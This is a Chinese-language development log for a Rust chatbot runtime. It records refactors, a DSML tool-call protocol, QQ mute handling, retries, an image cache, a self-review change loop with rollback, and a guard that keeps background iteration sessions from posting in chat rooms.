测试：`test_change_policy_tests`（测试路径识别、新增/修改分类）、
`finalize_blocks_a_change_that_edits_an_existing_test`、
`finalize_manual_approval_promotes_a_test_editing_change`、
`finalize_partial_canary_does_not_block_a_tested_change`。

### 3.26 重构第一步：迭代策略独立成模块（2026-10-29）

原来"这次改动能落地吗"的判断散在三处（summary 工具里查测试、finalize 里读 `requires_approval`、
agent 工具层做批准门控），加一条规则要改 6 个地方。现在收进 `crates/cordis-runtime/src/iteration/`：

- `policy.rs` —— 纯函数，不碰文件系统/时钟/host：
  `test_changes` / `is_test_path` / `canary_probe_verdict` /
  `node_declares_side_effects_in` / `promotion_verdict` /
  `BLOCKED_EDITS_EXISTING_TEST`。判据表就是一个 `match`，组合全覆盖；
  （`iteration_changes_docs_only` / `summary_rejection` 已于 2026-11-14 随写入门槛删除，
  见 3.41。）
- `report.rs` —— 结果措辞与批准门控：`iteration_result_json`（Promoted/Blocked/RolledBack 的
  真实回报）与 `approve_iteration_permission`（渠道给的能力位）。

`host.rs` 的 summary 与 finalize 现在只做副作用（落盘、恢复、promote），判定全部委托给
`iteration::policy`；`agent.rs` 只剩工具分发。测试随之搬家（policy 7 条、report 4 条）。

行数变化：`agent.rs` 4340 → 4144，`host.rs` 17106 → 16893，新增 `iteration/` 490 行。

**提交后继续做的**：去掉 `PluginIterationAgentSnapshot` 中间层（agent 阶段的结果现在直接是
`PluginIterationAgentRun`，字段不再抄两份）——迭代状态结构从 6 个降到 5 个。

**后续（未做）**：

1. 把 6 个迭代状态结构（Prepared/AgentState/AgentSnapshot/AgentRun/RunState/KernelResult）合成
   一个 `IterationRecord`；
2. 拆 `host.rs`（loader / snapshot / reload / iteration / tools / observability）；
3. 插件 ABI 引入 `&mut PluginInstance`（store/clock/logger 注入），去掉进程级 static；
4. 工件内容寻址 + 单一派生索引，`interfaces.json` 只作投影缓存。

### 3.27 host.rs 拆分（2026-10-29）

`crates/cordis-runtime/src/host.rs` **16,897 行** → `host/mod.rs` **6,861 行** + 子模块：

| 文件 | 行数 | 内容 |
|---|---|---|
| `host/mod.rs` | 6,861 | RuntimeHost 主体（boot/invoke/agent/tools） |
| `host/reload.rs` | 823 | reload / candidate / promote / rollback / approve / startup 重放 |
| `host/iteration_agent.rs` | 729 | 插件迭代 agent 的工具面（PluginIterationAgentBackend + AgentBackend） |
| `host/kernel.rs` | 632 | `impl RuntimeKernel` |
| `host/*_tests.rs`（19 个） | ~6,000 | 原先内联在 host.rs 里的测试 |

做法：`host.rs` → `host/mod.rs`；测试模块改 `#[cfg(test)] mod X;` 指向 `host/X.rs`；impl 块整块搬到子模块并把方法改成 `pub(crate)`/`pub(super)`（集成测试用到的保留 `pub`）。

工具经验：按大括号计数找模块末尾会被字符串里的 `{}` 带偏（第一版截断了 3 个文件）；稳妥做法是"下一个列 0 的顶层项之前、最后一个 `}` 行"。

验证：`cargo test -p cordis-runtime --lib` 986、`--test host_reload_arms` 14、
`-p cordis-cli` 48；fmt/clippy 干净。

### 3.28 B1 试过了，已回滚：工具调用回到回复通道（2026-10-30）

**试过的方案**：把"回复"从工具调用改成"助手正文即消息"，删掉 `{"action":...}` envelope 与整个
JSON 解析/重试回路。动机是 DSML 泄漏——模型把 `invoke_plugin(qq, qq_send, …)` 序列化成文本，
provider 没解析成 `tool_calls`，inbox 看到没有 `action` 的 JSON 就丢弃重试并刷屏。

**为什么回滚**：换掉回复通道后，"不说话"失去结构性表达。先是用 `[silence]` 标记，模型把它翻译成
`[寂静]`/`[沉默]`；改成 `[SILENCE]` + 识别本地化方括号后，仍然要在一个可翻译的自然语言通道里
编码一个符号。随后试的"回复闸门"（独立一次 YES/NO 调用）也不被接受：多一次模型调用，而且把
判断从主模型挪走了。

**现在的契约**（回到 dd56e41 的状态）：回复走工具调用 `invoke_plugin(qq, qq_send, …)`，
`{"action":"suspend"}` 表示本轮结束/不说话，`{"action":"respond","message":…}` 仍可用；
inbox 解析首个 JSON 值，未知 action 只写日志（不再往群里发横幅），格式异常横幅按会话节流。

**教训**：把"回复"从工具调用里拿出来，等于把"不说话"变成一种需要在正文里编码的符号；只要它是
符号，模型就会翻译它。结构化的东西（工具调用）才扛得住多语言与改写。

### 3.29 DSML：把被序列化的工具调用捞回来（2026-10-30）

DSML 泄漏是 provider 侧的低频行为（本地连打 8 次探针都是正常结构化 `tool_calls`，线上却偶发）。
既然格式无法先验确定，就在**协议层**做结构化恢复，而不是在 CLI 猜意图：

- `looks_like_serialized_call`：只有正文里出现 DSML 标记（`dsml` / `｜｜` / `<invoke` / `<tool_call`）
  才考虑，普通回复里出现 JSON 一律不动；
- `extract_json_objects`：按括号配对 + 字符串/转义感知，抽出正文里所有顶层 JSON 对象；
- `serialized_call_to_tool_call`：每个对象带 `node_id` 就还原成一次 `invoke_plugin` 调用
  （`payload_json` 就是该对象）；缺少 `plugin_path` 时由 `RuntimeHost::plugin_for_node` 在已加载
  快照里按节点唯一解析，找不到/有歧义就报明确错误；
- 命中时把 `content` 清空（那本来是序列化的调用，不是要发出去的话），并打
  `agent_dsml_salvage` 诊断（含完整原文），下一次真实泄漏就能留下确切样本。

验证：`cargo test -p cordis-runtime --lib` 990（新增 4 条 DSML 用例：还原、纯文本不误伤、
多对象保序、嵌套/转义提取），cli 49、qq 71、feishu 57，clippy 干净。

### 3.30 被禁言时 bot 自己知道（2026-10-30）

**症状**：bot 在群里被禁言后照旧"回复"，OneBot 每次返回失败，模型只知道"发送失败"，于是继续
尝试——它不知道自己被禁言了。

**做法**（qq 插件，全在渠道侧，kernel 不动）：

- `onebot_send_group_msg` 失败时向 OneBot 求证：`get_login_info` 拿自己的 uin →
  `get_group_member_info` 读 `shut_up_timestamp`（秒，0 表示未禁言），得到权威解禁时间；
- 求证不到但错误文案含 禁言 / mute / shut up 时，按 10 分钟兜底记录（至少让行为正确）；
- 记录进 `MUTE_UNTIL`（group → 解禁毫秒）：禁言期内 `qq_send` **直接拒绝**并返回
  `你在本群被禁言，消息未发送（…）。[muted: 约 N 分钟后解禁]`，不再打 API；
- 下一条入站消息的 `notes` 追加同一句 `[muted: ...]`——模型在**决定要不要说之前**就知道，
  而不是说完才看到失败；
- 发送成功即清除记录；提示词新增 MUTED 规则（不要重试、保持安静、解禁后自动恢复）。

验证：qq 75 单测（新增 4 条：文案识别、`shut_up_timestamp` 换算、分钟数四舍五入、表的记录/过期/清除），
kernel 990、cli 49、clippy 干净；16:28 重启，8099/8002 正常。

### 3.31 移除 `sync-plugin-docs`（2026-10-30）

**它做什么**：读 `artifacts/index.json`，把每个插件的 `docs` 再写成
`fixtures/plugins/<名>/docs/agent/interfaces.json`。

**为什么删**：

- `prepare_artifacts` 在构建 dylib 插件时**已经**写同一个文件
  （`cordis-tooling/src/lib.rs`：`write_pretty_json(&docs_path, &docs)`），所以它是同一个文件的
  第二个写入者，且唯一能做的事是"不重建、只刷新镜像"——恰好是镜像最容易与源码脱节的时刻；
- 运行时**不读**这份镜像：docs 的真相在 `artifacts/index.json`（loader 从那里取），镜像的唯一
  消费者是 tooling 的 `collect_files(include_docs)`，把它当迭代上下文文件塞进去，且缺失也容忍；
- 它带维护税：文档里被写成固定流程、每次要跑一次、忘了就陈旧，还制造了
  "每次重写都吃掉文件末尾换行"的 git 噪音。

**顺带修掉的换行根因**：`cordis_plugin_sdk::pretty_json` 直接返回
`to_string_pretty`，不带结尾换行，于是每次写盘都把文件的换行吃掉。现在它补一个 `\n`
（有单测断言"以且仅以一个换行结尾"），所有由它写出的文件（docs 镜像、artifact index）
从此不再产生 `\ No newline at end of file` 噪音。

**历史记录说明**：本文档早前章节（3.x）里的 `prepare-artifacts → sync-plugin-docs → reload`
流程描述保留原样，作为当时的部署记录；**现在请只跑 `prepare-artifacts`**。

### 3.32 失败不再靠"等下一条消息"：空补全与就地重试（2026-10-30）

**症状**：群里 bot 发「⚠️ LLM 请求失败（消息已暂存待重放）: LLM response invalid:
agent response had neither tool_calls nor final content」。一轮对话因为一次**空补全**
被整体丢弃，消息进 `pending`，而 `pending` 只在下一条消息到来时才重放——于是没人再说话，
它就永远不回了。另外群里出现过「我这边刚才调用模型失败了，你的消息我记下了，稍后会自动重试。」：
那是 cli 的 `OUTAGE_NOTICE`（`main.rs`），在失败落盘后按 10 分钟窗口节流发到群里，
不是客户端注入——早期判断错了，2026-10-30 更正。它进了历史后会被模型原样复读，所以现在
**不再发到群里**（只写日志），并从请求历史里过滤掉。

**两处改动**：

1. kernel（`agent.rs`）：空补全（既无正文也无 tool_calls）**不是**契约违规，是 provider 抖动。
   同一请求最多重发 `EMPTY_RESPONSE_RETRIES = 2` 次；拿到真回复即清零，只有连续失败才报错
   （错误文本带 after N retries）。
2. cli（`main.rs`）：`agent_send` 失败后**就地重试**（2s / 5s / 15s，共 3 次），而不是立刻写
   `pending` 等别人开口；三次都失败才 spill + 告示。`with_retries` 的 sleep 是注入的，策略可单测。

顺带：`is_client_notice_text` 把那条客户端告示（以及模型对它的复读）从请求历史里滤掉——它不含
对话内容，只提供模仿样本；只匹配 ≤120 字的短文本，真人长篇引用不受影响。

验证：runtime 993（空→真两次请求成功、持续空 2+1 次后失败、告示识别）、cli 52（重试成功/首次即成
功不等待/耗尽返回最后错误），clippy 干净；18:3x 重启，8099/8002 正常。

### 3.33 群图归档：入站图片落盘（2026-10-31）

**背景**：QQ 图片此前只有一个去处——`image_input` 下载字节、base64 内联进请求，看完即弃；
`[image: <url>]` 里的 QQ 链接还带时效，等于群里的图从来留不下来。

**实现**（`fixtures/plugins/qq`）：收到群消息时把图存到 `data/media/<群号>/`，文件名
`<时间戳>-<user>-<msg_id>-<序号>.<ext>`；配置 `data/qq_media_archive.json`
（默认启用、`groups: ["*"]`、`dir` 可改），私聊不存。

三条边界：

1. **旁路**：下载在独立线程（`spawn_media_archive` 真的 spawn），单张失败只记
   `[qq] media archive: …`，消息照常入队；单张 10s 超时 + 20MB 上限。
2. **去重前提**：放在事件去重之后，重复投递不会重复下载。
3. **可测**：`media_archive_dir` 公开给集成测试；下载线程本体 `media_archive_fetch_all`
   用本地 stub 服务直接单测（成功落盘 / 一张失败仍继续）。

### 3.34 房间 ↔ session 绑定持久化（2026-10-31）

**问题**：会话对象与快照本来就有（`data/sessions/*.json`，启动时 crash recovery 会读回），
但 cli 里 `session_key → session_id` 的映射是**纯内存**的，每次重启都为房间新建 session：
上下文断掉，磁盘快照变孤儿（实测积累了 675 个）。

**实现**：`data/sessions/index.json` 持久化绑定，tmp+rename 原子写；启动时读回并用
`agent_status` 探测，宿主没恢复的条目直接丢弃（同时重写索引）；新建会话时写入，
LRU 淘汰时同步删除。

**验证**：重启后同一房间仍是 `agent-session-1793381492493-1`，快照数不变（677），
重启后 16 条消息继续走同一个会话。

### 3.35 工具调用改走 DSML 文本协议（2026-10-31，协议形状已被 3.39 取代）

**动机**：`response_format: json_object` 与工具调用互斥——模型一想调工具就退化成
"只有空白 delta、`finish_reason=stop`、0 正文 0 调用"，一轮里重试 12 次全是同一请求。
同时 DeepSeek 本来就会把调用序列化成 DSML 文本（早期就靠 `salvage_serialized_tool_calls` 打捞）。

**改法**：请求里**不再发** `tools` / `tool_choice` / `response_format`；改为第二条 system
消息描述协议，并附一份紧凑工具目录（`node_id` + 一句话 + 参数名）：

```
<|DSML|tool_calls>
{"node_id": "read_file", "payload_json": {"path": "..."}}
</|DSML|tool_calls>
```

插件节点统一走 `invoke_plugin`（`payload_json` 内带 `plugin_path`/`node_id`/`payload_json`）。

**解析**：`salvage_serialized_tool_calls(content, tools)` 把块里的每个 JSON 对象变成
`LlmToolCall`：

- `plugin_path` 为空且 `node_id` 命中内核工具 → **直接调用**该工具（参数取 `payload_json`）；
- 否则包成 `invoke_plugin`（`plugin_path` 可为空，由 host 按节点反查插件）；
- id 为 `dsml-<序号>-<node>`，同一轮重复调同一节点不会撞 id。

**验证**：向 qq 插件 HTTP 端口注入一条签名事件（群 867130587），日志出现
`⚙ invoke_plugin {"plugin_path":"","node_id":"qq_send",…} -> ok sent`，且模型先调
`get_runtime_status` 拿到了真实状态——内核工具与插件节点两条路都通。

**副作用**：`session` 快照新增 `empty_response_strikes` 字段漏了 `#[serde(default)]`，
导致启动时 653 个旧快照解析失败被跳过；已补默认值，恢复 `recovered 677, skipped 1`。

### 3.36 回合结束改由 `suspend` 工具决定（2026-10-31）

**语义**：渠道会话的回合**不会因为模型停下来而结束**。模型只能通过工具说话（`qq_send`），
自己写的正文不发送；只有调用 `suspend` 才结束这一轮。这样"沉默"和"没写完"不再混淆。

**实现**：

- `AgentStartOptions.require_end_tool`（渠道 = true，shell = false），随会话快照持久化；
- 循环里把 `suspend` 从待执行调用里摘掉：它是标记，不是工具；
- 没有调用且没有标记 → 推一条 `[system] 这一轮还没结束…`，最多 3 次，仍不结束才报
  `agent turn never called the end tool (suspend)`；
- 协议提示里同步写明：正文不会发给任何人，结束时调用 `{"node_id":"suspend"}`。

**同时删掉的东西**：cli 侧的 JSON 信封（`parse_first_json` / `respond` / `suspend` 动作 /
格式错误重试 / `⚠️ 回复格式异常` 横幅 / `OUTAGE_NOTFY_WINDOW` 节流表）。正文即丢弃，
`outbound_replies` 只从工具调用里取真正发出的文本。

**验证**：注入签名事件后日志为 `⚙ invoke_plugin … qq_send → ok sent`，随后
`sent 1 message(s) through tools`，全程没有正文被发到群里。

### 3.37 agent loop 移出 kernel（进行中，2026-10-31）

目标与分阶段计划见 [agent-loop-extraction.md](agent-loop-extraction.md)。第一步（抽
`agent_api` 接缝类型）已完成并提交（`ac4d055`）；后续步骤是 `AgentLoop` 注入点、
`crates/cordis-agent` 建 crate 搬运循环、以及 `iteration/` 随之迁出。

动机：`agent.rs` 4585 行、是仓库唯一被 coverage 排除的面，而这一晚所有的行为改动
（B1 回滚、DSML 协议、end-tool 语义）都必须改 kernel + 全量重建 + 重启。

### 3.38 被预算剥掉的图片可以取回：`view_image` + 内容寻址缓存（2026-11-05）

**问题**：请求体字节预算把超预算的历史图片换成一行占位符
（`[image omitted to fit request byte budget; sha256:<8位>; <W>x<H> <fmt>]`），
占位符只带摘要前 8 位与尺寸——模型从此**永远**看不到那张图，也没有任何"取回"的
通道。图片在请求装配时被剥掉、原始字节随之丢弃，这是 `image_budget` 上线后遗留的
单向门。

**实现**（kernel）：

1. **内容寻址缓存**（新模块 `cordis-runtime/src/image_cache.rs`）：kernel 下载入站
   图片时把原始字节写到 `data/media/<sha256>`，同名文件已存在就跳过（`store`，
   临时文件 + rename）。下载入口是 `RuntimeHost::image_parts_for_batch` 注入的
   `image_cache::caching_fetcher`。
2. **占位符带地址**：`placeholder_for` 追加 `path data/media/<sha256>`（**全量**摘要，
   相对仓库工作目录），于是占位符本身就是缓存地址；`sha256:<8位>` 仍保留给人和
   `sha256` 前缀查选用。占位符仍是纯函数——路径由摘要推出来，不查盘。
3. **新工具 `view_image`**（kernel 工具，加入 `shell_agent_tools()` 与
   `RuntimeShellAgentBackend::execute_tool`）：入参 `{"path": "..."}` 或
   `{"sha256": "..."}` 二选一；路径必须是 `data/media/<name>` 形状
   （绝对路径、`..`、子目录一律拒；`<name>` 是完整摘要时自动回退
   `<name>.png`）。`sha256` 接受 `sha256:<hex>` 或裸 hex：
   完整 64 位精确定位内容寻址的 `data/media/<hex>.png`（找不到再回退到入站缓存
   沿用的无扩展名 `<hex>`），8~63 位仍在缓存目录里做唯一前缀匹配。返回
   `{"ok":true,"attached":"data/media/<sha256>"}`，并把该图放进 backend 的
   `attached` 队列。
4. **下一次请求带回来**：循环在每次工具轮结束、准备 `continue` 之前取走队列
   （`attach_recovered_images`），作为一条 user 消息追加，然后对整个 `messages`
   重跑 `enforce_image_budget`——**先扣本轮新图、再扣队列**，装不下的图丢弃并在
   附言里写明张数，整条请求仍 ≤ `INLINE_IMAGE_BUDGET_BYTES`。队列绑定在一次
   `respond` 上（backend 生命周期），回合结束即丢，因此不会跨轮泄漏图片。
5. **vision 插件**：`read_local_image` 从"只许 `/tmp`"放宽到"`/tmp` 或
   `data/media/` 下的文件"（先拒 `..`，再 canonicalize 后判断形状），
   `load_source(path=…)` 因此也能读回占位符里的地址。
6. **生图也落进同一个缓存（2026-11-14）**：`image_gen` 插件生成成功后把 PNG
   字节写成 `data/media/<sha256>.png`，并在结果里回传 `sha256` / `media_path` /
   `media_cached`；bot 没有文件写权限，但可以直接
   `view_image {"sha256":"sha256:<digest>"}` 看自己刚画的图，自查画面是否崩坏。
   缓存写失败只记一行 `eprintln!` 并回 `media_cached:false`，生图本身仍然成功。
   该通道只解析本机 `data/media/` 缓存，**不接受 URL**，因此不是 SSRF 入口，
   也不扩大文件读权限（只能读到已在缓存里的图）。

**验证（2026-11-14 补充）**：`image_cache` 新增 4 条（`sha256:` 与裸 hex 同路径、
非法 hex/长度拒绝、缺失报 `no media file for <hash>`、`.png` 与旧无扩展名回退），
`image_gen` 新增 6 条（FIPS 向量、内容寻址幂等落盘、目录不可建、写/rename 失败、
缓存失败不影响生图、检入 docs 与导出 schema 逐字段一致），agent 端到端新增 1 条；
两个 workspace 的 clippy `-D warnings` 均干净。

**边界**：取回是**一次性**的——图片只出现在取回后的那一次请求里，不进 history；
模型需要再看一次就再调一次 `view_image`。这是有意的：历史里只保留可寻址的占位符，
避免"取回"变成绕开字节预算的后门。

**验证**：runtime 963 lib 测试（`image_cache` 16 条、`image_tools` 3 条）、agent 81 条
（端到端：占位符 → 调 `view_image` → 下一次请求里图回来）、vision 11 条；clippy
`-D warnings` 干净。

### 3.39 工具调用改成模型自己写的 DSML 方言（2026-11-09）

**动机**：3.35 让模型把 JSON 塞进 `<|DSML|tool_calls>`。可它几乎不这么写——
685 个快照里有 93 轮写的是另一种形状：

```
<｜｜DSML｜｜calls>
<｜｜DSML｜｜invoke name="search_code">
<｜｜DSML｜｜parameter name="path" string="true">plugins</｜｜DSML｜｜parameter>
</｜｜DSML｜｜invoke>
</｜｜DSML｜｜calls>
```

JSON 扫描器读不懂它，于是那一轮**一个调用都没有**：渠道会话不调 `suspend`，
一直 nudge 到上限，机器人沉默。与其继续纠正模型，不如把它的写法变成官方协议。

**改法**：DSML 方言成为唯一的协议实现（现位于
`crates/cordis-plugin-sdk/src/dsml.rs`，kernel 与 provider 共用）。

- `parse` 接受 `<|DSML|calls>` / `<|DSML|invoke name=…>` / `<|DSML|parameter name=…>`，
  管道符两种宽度（`|` 与全角 `｜`）都收，标签名后允许空格；
- 参数值是字面文本；`string="true"` 标记保持字符串，否则若像 JSON 字面量则按 JSON 解析；
- `render` 产出同一种形状，提示词与历史都由它渲染——**模型模仿的是历史**；
- 解析结果仍走原来的 `serialized_call_to_tool_call_at` 解析：内核工具直呼、
  `invoke_plugin` 拆内层节点、裸插件节点走 `invoke_plugin`；
- 旧的 `<|DSML|tool_calls>{"node_id":…}` 与裸 JSON 仍能解析，仅用于重放旧快照。

**同时清掉的两处陈旧指令**：`shell_agent_system_prompt` 仍写着
"Your final output must be `{"action":"suspend"}`"，`wrap_inbox_batch` 仍写着
"output exactly `{"action":"suspend"}`"——两条都在教一个不存在的 JSON 协议，
与 DSML 提示词互相矛盾，已改为「调用 suspend 工具」。

**验证**：`a_dsml_invoke_block_ends_the_turn`（只有文本标记、没有结构化
`tool_calls`，回合仍结束）与 `a_dsml_plugin_node_reaches_the_host`（插件节点被解析成
真实调用）两个端到端用例；另有 12 条解析单测覆盖全角/双管道、无闭合标签、
JSON 参数、单引号属性、渲染往返。

### 3.40 反思从“写日记”变成可应用、可复核、可回滚的改动（2026-11-13）

**问题**：`reflect_on_failures` 每 10 分钟看机械失败签名，`review_recent_conversations`
每小时让模型读自己的对话并把结论写进 `data/reviews/`。但结论只是文字：下一小时
的复盘看不到自己上小时改了什么，更无法判断“改好了没有”。这不是自我改进，是日记。

**改法**（`crates/cordis-runtime/src/selfcheck.rs` + `crates/cordis-cli/src/main.rs` 接线）：

- 新增 `ChangeTarget{Persona,Policy,Memory,Code,Capability}`、
  `ChangeState{Applied,Kept,Reverted}` 与
  `Change{id,target,summary,expectation,applied_at_ms,rollback,state}`，落
  `data/changes.json`（数组，原子写）。
- `review_prompt_after` 末尾要求模型给一个 ```json 代码块：
  `{"changes":[{target,scope,summary,expectation,value}],"verdicts":[{id,state,reason}]}`。
  `parse_review` 是纯函数：无代码块 / JSON 坏掉 → `None`（原始复盘仍落盘），
  多块与多 changes 合并，未知 verdict 丢弃。
- 数据道应用前把旧值写进 `data/changes-backup/<id>-<ts>.json`（`rollback` 同份），
  再原子写目标：
  - `persona` → `RuntimeHost::set_soul`。**权威存储由 host 每次解析**：加载了
    `soul_store` 插件（`data/souls.db` SQLite）时走插件，否则回落 kernel 的
    `data/souls/*.json`；CLI 不链 rusqlite。**人格现在是累积式**：复盘提示词带上
    当前人格全文，模型必须给出完整新版本；应用前 `dropped_without_leave` 拒绝任何
    未在 `drops` 里声明的旧句删除。
  - `policy` → 只改 `data/qq_reply_policies.json` 的 `groups[<gid>].policy`，`enabled` 不动。
  - `memory` → 追加到 `data/qq_group_memory.json` 对应群的 `memory`。
- 下一次复盘把仍处于 `Applied` 的改动连预期一起放进提示词，要求逐条回答
  `kept` / `reverted` + 理由。`reverted` 用 `rollback` 恢复后置 `Reverted`；`kept`
  置 `Kept`；没有判断保持 `Applied` 下轮再问。
- `code` 道不自动应用：写到 `data/proposals/<id>/proposal.json` + `patch.diff`，
  交给既有 `cordis-agent/src/gate.rs`；回归测试“改前必失败、改后必通过”才
  `git apply`。没有 patch 则记录 `no machine-checkable proposal`，不产生 `Change`。
- `capability` 道记录“这件事我做不到，因为缺某个工具/系统能力”，同样不自动应用：
  - 复盘提示词在格式说明之后、对话之前新增一段，要求逐条说出“哪些请求因为缺能力
    没能服务、缺什么、值不值得补”，值得补就给 `target:"capability"` 的改动。
    判断完全交给模型，不用关键词匹配“我说了我做不到”。
  - 给了 `package`+`test`+`patch` 就与 `code` 同路径过门禁；没给则由
    `stage_capability` 写 `data/proposals/<id>/report.md`（“尚无实现”+summary/
    expectation），并在 `changes.json` 留一条 `Capability` 记录（`Applied`、
    `rollback` 为空对象），下轮复盘仍能看到缺口。
  - `reconcile_verdicts`：`reverted` = 评估后不值得补，置 `Reverted` 且不恢复任何
    东西（`revert_change` 对 `Capability` 是 no-op）；`kept` = 确实值得补，置 `Kept`。

**验证**：`cargo test -p cordis-runtime --lib selfcheck` 覆盖解析（无块/坏 JSON/
多 changes/多块/非 kept-reverted 判定）、三种数据道的应用与回滚、备份先于写入、
原子写失败臂、代码提案形态、`capability` 的解析/无 patch 报告/有 patch 提案形态/
报告写入失败臂/`reverted` 不动文件；CLI 侧只做接线。

**仍未闭环**：code 改动的回滚依赖 `git apply --reverse` 与提案文件仍在原处；如果
工作树在两次复盘之间被手工改过，reverse 会失败并保持 `Applied`（不会误报成功）。
另外 `persona` 的旧键（`qq:<gid>#group`）在 host 回落读取时能读到，但回滚写入的是
新键 `qq:group:<gid>`，旧行本身不会被删除。`capability` 被判定 `kept` 后状态是
`Kept`，而 `Change::pending` 只挑 `Applied`，所以“值得补但还没造”的缺口下一轮
不会再出现在待判定列表里——若要它持续可见，需要让 `pending` 也保留这类记录，或在
`kept` 后另开一个待办状态。

### 3.41 迭代不再要求特定的 summary 工具调用（2026-11-14）

**症状**：线上 `iteration_total=19`、`promote=0`；每次都在 agent 阶段回滚，错误固定为
`plugin iteration agent session … exited without calling record_iteration_summary`。

**确认的机制**（不是 `suspend` 本身）：

- 迭代会话由 `start_iteration_session` 创建时没有设置 `require_end_tool`，所以
  `suspend` 根本不在它的工具目录里；迭代会话靠**任何一条纯文本回合**结束（或显式
  `record_iteration_summary`）。模型试 `suspend` 只会收到 unknown-tool 提示，随后
  通常以纯文本收尾。
- `record_iteration_summary` 只在 `verification_successes > 0` 后才出现在目录里，
  且自身还有"代码改动必须带测试"的门槛。模型没调到或被拒后以文本收尾，driver 就把
  "没有 summary 工具调用"当成整轮失败。

**改法**（`crates/cordis-agent/src/iteration/driver.rs`）：

- 抽出 `resolve_iteration_summary(recorded, changed_paths, last_message, iteration_id)`：
  显式 summary 优先；没有时若有改动，用 agent 最后一条 assistant 文本（前 500 字符，
  空则 `iteration <id>: <n> file(s) changed`）合成 `RecordIterationSummaryArgs`；
  无改动则返回 `ended without changing any file: there is nothing to promote`。
- `record_agent_outcome` 在 driver 的 agent 阶段调用它；合成时 `eprintln!`
  `iteration <id>: no summary tool call; synthesised from <n> changed paths`，并把
  合成文本写回 `derived_edit_plan.summary`。
- 删除 `host::missing_summary_error`（旧误导文案的唯一来源）。

**测试**：6 个纯函数单测（显式优先 / 文本合成 / 500 字符截断 / 空文本回退 / 无改动报错 /
最后一条 assistant 选取）+ 3 个 driver 集成用例（无 summary 有改动继续、无改动失败、
显式优先）。

**后续修正（2026-11-14）**："任何非 docs 代码改动都必须带测试"这条约束已从
`record_iteration_summary` 的写入门槛（`policy::summary_rejection`）**下移到验证阶段**：
`verify_plugin_iteration` 跑 `cargo test`，`promotion_verdict` 在
`VerifierVerdict::Fail` 时回滚。理由：写 summary 时校验会挡住本来就无法自带测试的
改动——只改清单文件（例如给 web 插件加 gzip feature 只动 `Cargo.toml`）的迭代永远
无法显式记录 summary；而验证阶段对所有改动一视同仁。`record_iteration_summary` 仍保留
两条拒绝：至少一次改动 + 至少一次成功验证；scaffold 子插件必须有一条宿主侧集成改动
（`ensure_scaffold_integration_edits`）。

**未一并处理的相邻缺口**（单列，不在本次改动内）：

- 合成路径不经过 `ensure_scaffold_integration_edits`，也不重算
  `requires_approval`；若 agent 改了既有测试却以文本收尾，审批门不会亮。
- `tests_command` / `safety_command` 在 `PluginIterationAgentRun` 里本就没有字段，
  driver 的 `state.tests_command` 从未被 agent 的 summary 填充（既有缺口）。

### 3.42 迭代会话不直接对房间说话，只向前台会话汇报（2026-11-18）

**问题**：迭代会话跑在某个群/单聊的对话之外，但它可以用 bot 的身份直接往那个房间
发消息——群里因此出现一段没有上下文的长篇分析：说话的一方不在那段对话里，听到的
人却以为它是这个房间里的人。

**规则**：迭代会话可以给前台 bot 会话传话，但不能自己直接对房间说话。

**判据**（`crates/cordis-runtime/src/agent_tools.rs`）：

- `is_channel_speak_tool(name, plugin_path)`——渠道发言工具是**插件自己的出站节点**，
  命名形状为 `<plugin>_send`（伴随节点 `<plugin>_send_image`）。这是结构性判据，
  不是插件白名单：新渠道只要按规定命名，加载当天就被覆盖，不存在"下次加渠道又漏"。
  `plugin_path` 允许带 `/`，取最后一段作为插件名。
- `is_channel_speak_node(plugin_path, node)`——再要求节点 `agent_accessible`。agent
  不能调的节点本来就不是工具。
- `guard_iteration_channel_speak(...)`——真正的闸门在 `agent_invoke_plugin`（调用方
  session id 现在随调用传入）：会话 kind 为 `plugin_iteration` 且节点是渠道发言节点时，
  直接返回具名拒绝 `channel_speak_refusal`（错误文本逐字节断言）。即使将来迭代会话
  意外拿到 `invoke_plugin`，也发不出去。
- 迭代 agent 的工具目录（`PluginIterationAgentBackend::tool_specs`）是内核工具的
  allowlist，加上 `my_team` / `send_to_session`；渠道节点不在目录里（单测逐名断言
  `qq_send` / `feishu_send` / `feishu_send_image` 均缺席）。房间会话仍保留
  `invoke_plugin` 网关，渠道发言能力没有被误删。

**父子关系**：`agent_request_iteration(session_id, …)` → `IterationRunner::iterate(…,
origin_session_id)` → `driver::iterate_plugins` → `start_iteration_session`。迭代会话的
`spawned_by` 是发起它的前台会话（`my_team` 的 `spawned_by` / `reachable` 都指向它）；
发起方未知（CLI 直接触发）或已失效时回落主会话，无主会话时是根。

**传话的消息体**：`agent_send_to_session` 在投递前加一行
`[forwarded from <kind> session <id>]\n`（`forwarded_session_input`，逐字节单测）。
接收方按普通用户输入处理，但能看出这条不是房间里的人说的，从而自己决定要不要、以及
怎样对群里说。`send_to_session` 的返回值新增 `delivered_input`，便于断言与排障。

**邮箱（目标正在跑 turn 时）**：`agent_send_to_session` 先解析目标；正在跑 turn 的
会话虽然暂时不在 `agent_sessions` 里，但只要节点树里 `live` 就仍然可寻址
（`agent_resolve_session` 的节点树回退）。此时 `agent_send` 返回
`AgentSessionBusy`，`send_to_session` **不再把消息丢掉**，而是压进该会话的待投递
队列并返回 `{"delivered": false, "queued": true, "dropped_oldest": …}`。
队列是**每会话独立**的（不能用全局 `AGENT_INJECT_QUEUE`：那个队列会被任意正在跑
turn 的会话 drain，迭代会话自己就可能把刚排给前台的消息吃掉），上限 8 条；溢出时
丢弃最旧一条并打印一行具名诊断 `mailbox_overflow_diagnostic`（逐字节单测）。
`agent_send_inner` 在确认会话可用之后、进入 `respond` 之前取走队列，用
`merge_queued_inputs` 把排队输入拼到本轮开场用户消息之前——所以前台会话在
**下一轮**（通常是房间的下一条消息）一定会看到这份汇报，由它决定要不要对群里说。
会话 `drop_session` 时队列一并清除，避免复用 id 时串话。

**测试**：`agent_tools` 单测（判据正反例 / 不可访问节点 / 闸门拒绝文本 / 房间目录
仍含 `qq_send`）、`session_tree_tests`（迭代挂发起方、未知发起方回落 main、前缀逐字节、
目标忙→queued、队列满丢最旧并诊断、下一轮消费、drop 清队列、空闲仍立即投递）、
`iteration_pipeline`（迭代目录含团队工具且不含渠道发言工具）、`imp`（房间会话保留
`invoke_plugin` 与 `send_to_session`）。

**遗留**：队列只在**下一次** `agent_send` 时消费；如果前台房间长时间没有新消息，
汇报会一直待在队列里（不会主动开一轮）。主动开一轮会让 bot 在没人说话的群里发言，
本就不该做；需要时由 selfcheck/运维触发一轮即可。

### 3.43 迭代读文件不再要求「先改过」：准入与排序分家（2026-11-25）

`request_iteration {"plugin_path":"/"}` 的 agent 第一步读文件就被拒：
`context file is not available in this plugin iteration session: …`。原因：`read_context_path`
的准入绑在 `all_context_paths` 上，而后者只在 `apply_operations` 里对**已编辑**路径追加
